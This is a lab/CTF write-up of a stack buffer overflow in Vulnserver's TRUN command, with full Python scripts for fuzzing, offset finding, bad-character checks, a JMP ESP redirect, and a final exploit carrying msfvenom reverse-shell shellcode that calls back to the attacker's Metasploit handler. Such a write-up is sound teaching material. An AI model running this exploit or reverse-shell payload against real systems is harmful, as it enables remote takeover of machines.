# Vulnserver Buffer Overflow — CTF / Homelab Write-up

I exploited a stack-based buffer overflow in Vulnserver's `TRUN` command and got a reverse shell on the target box. This is a step-by-step record of what I did, from finding the vulnerable command all the way to running `whoami` on the remote machine.

**Target:** Vulnserver running on Windows 10 (build 10.0.19045.2965) at `172.16.19.132:9999`
**My machine:** `172.16.19.1`
**Tools:** Immunity Debugger + mona.py on the target, Python 3 and SPIKE on my machine

---

## Step 1 — Fuzzing the commands with SPIKE

I started by fuzzing Vulnserver's commands to find which one crashes. I wrote two SPIKE scripts.

[trun.spk](./trun.spk):
```
s_readline();
s_string("TRUN ");
s_string_variable("0");
```

[stats.spk](./stats.spk):
```
s_readline();
s_string("STATS ");
s_string_variable("0");
```

Then I ran each one through the SPIKE binary:
```bash
generic_send_tcp 172.16.19.132 9999 trun.spk 0 0
```

The `TRUN` command crashed the server. That gave me my attack vector.

---

## Step 2 — Confirming the crash with 1.py

Next I wrote [1.py](./1.py) to send increasingly large buffers to `TRUN /.:/`, starting at 100 bytes and adding 100 bytes each round:

```python
#!/usr/bin/env python3

import socket
import time

HOST = "172.16.19.132"
PORT = 9999

buffer_size = 100

while True:
    buffer = b"A" * buffer_size

    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(2)

        print(f"[*] Connecting with {buffer_size} bytes...")
        s.connect((HOST, PORT))
        s.sendall(b"TRUN /.:/" + buffer)
        print(f"[+] Sent {buffer_size} bytes")

        time.sleep(2)
        s.close()
        buffer_size += 100

    except ConnectionRefusedError:
        print(f"\n[!] Target is no longer accepting connections.")
        print(f"[!] Crash likely occurred around {buffer_size} bytes.")
        break

    except (ConnectionResetError, BrokenPipeError, socket.timeout) as e:
        print(f"\n[!] Connection lost at {buffer_size} bytes: {e}")
        print("[!] Check vulnserver/debugger.")
        break

    except Exception as e:
        print(f"\n[!] Error at {buffer_size} bytes: {e}")
        break
```

When the target stopped accepting connections, I knew the buffer had smashed the stack and overwritten the return address.

---

## Step 3 — Finding the exact EIP offset

I first sent a cyclic pattern with [2.py](./2.py) to see the crash pattern in Immunity Debugger:

```python
#!/usr/bin/env python3
import sys
import socket

HOST = "172.16.19.132"
PORT = 9999

offset = b"Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1..."  # full cyclic pattern in 2.py

try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((HOST, PORT))
    s.sendall(b"TRUN /.:/" + offset)
    s.close()
except Exception:
    print("Error connecting to server")
    sys.exit()
```

Then I pinpointed it with [3.py](./3.py) by sending 2003 `A`s followed by 4 `B`s:

```python
#!/usr/bin/env python3
import sys
import socket

HOST = "172.16.19.132"
PORT = 9999

offset = b"A"*2003 + b"B"*4

try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((HOST, PORT))
    s.sendall(b"TRUN /.:/" + offset)
    s.close()
except Exception:
    print("Error connecting to server")
    sys.exit()
```

EIP showed `0x41414141` / `0x42424242` ("BBBB"), which confirmed the offset was exactly **2003 bytes**. The first 2003 bytes fill the buffer, and the next 4 bytes land directly in EIP.

---

## Step 4 — Checking for bad characters

I wrote [4_bad_chars.py](./4_bad_chars.py) to send every byte from `\x01` to `\xff` after the offset:

```python
#!/usr/bin/env python3
import sys
import socket

HOST = "172.16.19.132"
PORT = 9999

bad_chars = (
    b"\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x0c\x0d\x0e\x0f"
    b"\x10\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f"
    b"\x20\x21\x22\x23\x24\x25\x26\x27\x28\x29\x2a\x2b\x2c\x2d\x2e\x2f"
    b"\x30\x31\x32\x33\x34\x35\x36\x37\x38\x39\x3a\x3b\x3c\x3d\x3e\x3f"
    b"\x40\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4a\x4b\x4c\x4d\x4e\x4f"
    b"\x50\x51\x52\x53\x54\x55\x56\x57\x58\x59\x5a\x5b\x5c\x5d\x5e\x5f"
    b"\x60\x61\x62\x63\x64\x65\x66\x67\x68\x69\x6a\x6b\x6c\x6d\x6e\x6f"
    b"\x70\x71\x72\x73\x74\x75\x76\x77\x78\x79\x7a\x7b\x7c\x7d\x7e\x7f"
    b"\x80\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f"
    b"\x90\x91\x92\x93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f"
    b"\xa0\xa1\xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf"
    b"\xb0\xb1\xb2\xb3\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf"
    b"\xc0\xc1\xc2\xc3\xc4\xc5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf"
    b"\xd0\xd1\xd2\xd3\xd4\xd5\xd6\xd7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf"
    b"\xe0\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\xe9\xea\xeb\xec\xed\xee\xef"
    b"\xf0\xf1\xf2\xf3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\xfc\xfd\xfe\xff"
)

offset = b"A"*2003 + b"B"*4 + bad_chars

try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((HOST, PORT))
    s.sendall(b"TRUN /.:/" + offset)
    s.close()
except Exception:
    print("Error connecting to server")
    sys.exit()
```

I compared the stack dump in Immunity Debugger against the byte range. Every byte from `\x01` to `\xff` came through intact, so there were no bad characters to worry about apart from the null byte `\x00`, which I excluded from the shellcode anyway.

---

## Step 5 — Finding a JMP ESP

I opened Immunity Debugger and ran `!mona modules` to find a loaded module without ASLR or SafeSEH. `essfunc.dll` was the one — Rebase=False, SafeSEH=False, ASLR=False.

![mona modules output showing essfunc.dll without protections](./swappy-20261006_183746.png)
*`!mona modules` — essfunc.dll has no ASLR, no SafeSEH, no Rebase*

I confirmed the bytes for a `JMP ESP` with nasm: `FFE4`.

![nasm showing JMP ESP is FFE4](./swappy-20261006_183804.png)
*`nasm_shell.rb` — JMP ESP assembles to `FFE4`*

Then I searched for that opcode inside the module:
```
!mona find -s "\xff\xe4" -m essfunc.dll
```

It returned 9 results. I picked the first one, `0x625011af`.

![mona find results for FFE4 in essfunc.dll](./swappy-20261006_183928.png)
*`!mona find -s "\xff\xe4" -m essfunc.dll` — 9 JMP ESP gadgets, first at 0x625011af*

I wrote [5.py](./5.py) to overwrite EIP with that address in little-endian (`\xaf\x11\x50\x62`):

```python
#!/usr/bin/env python3
import sys
import socket

HOST = "172.16.19.132"
PORT = 9999

# 0x625011af

offset = b"A"*2003 + b"\xaf\x11\x50\x62"

# in x86 we have little endian format where you have all the bytes in reverse
# Hence this is just 2003 A's + address of instruction(JMP ESP)
# the address points to code of essfunc.dll which just reads FFE4 -> JMP ESP

try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((HOST, PORT))
    s.sendall(b"TRUN /.:/" + offset)
    s.close()
except Exception:
    print("Error connecting to server")
    sys.exit()
```

![5.py in nano with the JMP ESP address](./swappy-20261006_184739.png)
*[5.py](./5.py) in nano — 2003 A's plus the little-endian JMP ESP address*

I set a breakpoint at `625011af` in Immunity Debugger to verify it really lands on a `JMP ESP`:

![breakpoint set at 625011af showing JMP ESP](./swappy-20261006_185231.png)
*Breakpoint at `625011af` — the instruction is `FFE4 JMP ESP`*

After running `5.py`, the debugger stopped exactly at that address with EIP = `625011af`. That confirmed the redirect worked.

![registers showing EIP = 625011af](./swappy-20261006_185444.png)
*EIP = `625011af` after the crash — execution landed on JMP ESP*

---

## Step 6 — Generating the shellcode

I generated a reverse shell with msfvenom, using my IP as LHOST, port 4444, removing the null byte, and using the shikata_ga_nai encoder:

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=172.16.19.1 LPORT=4444 EXITFUNC=thread -f c -a x86 -b '\x00'
```

It produced 351 bytes of shellcode.

![msfvenom generating the reverse shell shellcode](./swappy-20261006_185751.png)
*msfvenom generating the 351-byte `windows/shell_reverse_tcp` shellcode*

---

## Step 7 — Building the final exploit

I put everything together in [6_exploit.py](./6_exploit.py): 2003 `A`s, the JMP ESP address, a 32-byte NOP sled, and the shellcode.

![cat 6_exploit.py showing the final payload](./swappy-20261006_190420.png)
*[6_exploit.py](./6_exploit.py) — full payload: offset + JMP ESP + NOP sled + shellcode*

```python
#!/usr/bin/env python3
import sys
import socket

HOST = "172.16.19.132"
PORT = 9999

# 0x625011af

executable_code= (
b"\xbe\x7c\x9a\xdc\x97\xda\xc7\xd9\x74\x24\xf4\x5d\x33\xc9"
b"\xb1\x52\x31\x75\x12\x83\xed\xfc\x03\x09\x94\x3e\x62\x0d"
b"\x40\x3c\x8d\xed\x91\x21\x07\x08\xa0\x61\x73\x59\x93\x51"
b"\xf7\x0f\x18\x19\x55\xbb\xab\x6f\x72\xcc\x1c\xc5\xa4\xe3"
b"\x9d\x76\x94\x62\x1e\x85\xc9\x44\x1f\x46\x1c\x85\x58\xbb"
b"\xed\xd7\x31\xb7\x40\xc7\x36\x8d\x58\x6c\x04\x03\xd9\x91"
b"\xdd\x22\xc8\x04\x55\x7d\xca\xa7\xba\xf5\x43\xbf\xdf\x30"
b"\x1d\x34\x2b\xce\x9c\x9c\x65\x2f\x32\xe1\x49\xc2\x4a\x26"
b"\x6d\x3d\x39\x5e\x8d\xc0\x3a\xa5\xef\x1e\xce\x3d\x57\xd4"
b"\x68\x99\x69\x39\xee\x6a\x65\xf6\x64\x34\x6a\x09\xa8\x4f"
b"\x96\x82\x4f\x9f\x1e\xd0\x6b\x3b\x7a\x82\x12\x1a\x26\x65"
b"\x2a\x7c\x89\xda\x8e\xf7\x24\x0e\xa3\x5a\x21\xe3\x8e\x64"
b"\xb1\x6b\x98\x17\x83\x34\x32\xbf\xaf\xbd\x9c\x38\xcf\x97"
b"\x59\xd6\x2e\x18\x9a\xff\xf4\x4c\xca\x97\xdd\xec\x81\x67"
b"\xe1\x38\x05\x37\x4d\x93\xe6\xe7\x2d\x43\x8f\xed\xa1\xbc"
b"\xaf\x0e\x68\xd5\x5a\xf5\xfb\x76\x8a\xe6\xfa\xee\xa9\x08"
b"\xec\xb2\x24\xee\x64\x5b\x61\xb9\x10\xc2\x28\x31\x80\x0b"
b"\xe7\x3c\x82\x80\x04\xc1\x4d\x61\x60\xd1\x3a\x81\x3f\x8b"
b"\xed\x9e\x95\xa3\x72\x0c\x72\x33\xfc\x2d\x2d\x64\xa9\x80"
b"\x24\xe0\x47\xba\x9e\x16\x9a\x5a\xd8\x92\x41\x9f\xe7\x1b"
b"\x07\x9b\xc3\x0b\xd1\x24\x48\x7f\x8d\x72\x06\x29\x6b\x2d"
b"\xe8\x83\x25\x82\xa2\x43\xb3\xe8\x74\x15\xbc\x24\x03\xf9"
b"\x0d\x91\x52\x06\xa1\x75\x53\x7f\xdf\xe5\x9c\xaa\x5b\x7e"
b"\xb9\x65\x6c\xe9\x98\x10\x31\x77\x1b\xcf\x76\x8e\x98\xe5"
b"\x06\x75\x80\x8c\x03\x31\x06\x7d\x7e\x2a\xe3\x81\x2d\x4b"
b"\x26"
)

knobs = b"\x90" * 32

payload = b"A"*2003 + b"\xaf\x11\x50\x62" + knobs + executable_code

try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((HOST, PORT))
    s.sendall(b"TRUN /.:/" + payload)
    s.close()
except Exception:
    print("Error connecting to server")
    sys.exit()
```

The payload is `A` × 2003 to reach EIP, `\xaf\x11\x50\x62` to redirect to `JMP ESP`, a NOP sled of `\x90` × 32, then the shellcode.

---

## Step 8 — Catching the reverse shell

I set up a handler in Metasploit:
```bash
msfconsole
use exploit/multi/handler
set payload windows/shell_reverse_tcp
set LHOST 172.16.19.1
set LPORT 4444
exploit
```

Then I ran the exploit:
```bash
./6_exploit.py
```

The handler caught the connection and dropped me into a shell. I ran `whoami` and got `evilcorp\fcastle`.

![running the exploit and getting the shell](./swappy-20261006_191250.png)
*Running `6_exploit.py` — handler on `172.16.19.1:4444` catches the shell from `172.16.19.132`*

![final exploit payload and whoami output](./swappy-20261006_191405.png)
*The final payload in 6_exploit.py and `whoami` → `evilcorp\fcastle`*

---

## Result

I successfully exploited the `TRUN` stack overflow, bypassed ASLR/SafeSEH by using a `JMP ESP` from `essfunc.dll`, and got a reverse shell as `evilcorp\fcastle` on the Windows target.

**Files used:** [trun.spk](./trun.spk), [stats.spk](./stats.spk), [1.py](./1.py), [2.py](./2.py), [3.py](./3.py), [4_bad_chars.py](./4_bad_chars.py), [5.py](./5.py), [6_exploit.py](./6_exploit.py), [generic_send_tcp](./generic_send_tcp), [mona.py](./mona.py)

**References:** [Vulnserver](https://github.com/stephenbradshaw/vulnserver) · [mona.py](https://github.com/corelanc0d3r/mona) · [Corelan exploit tutorials](https://www.corelan.be/index.php/articles/)
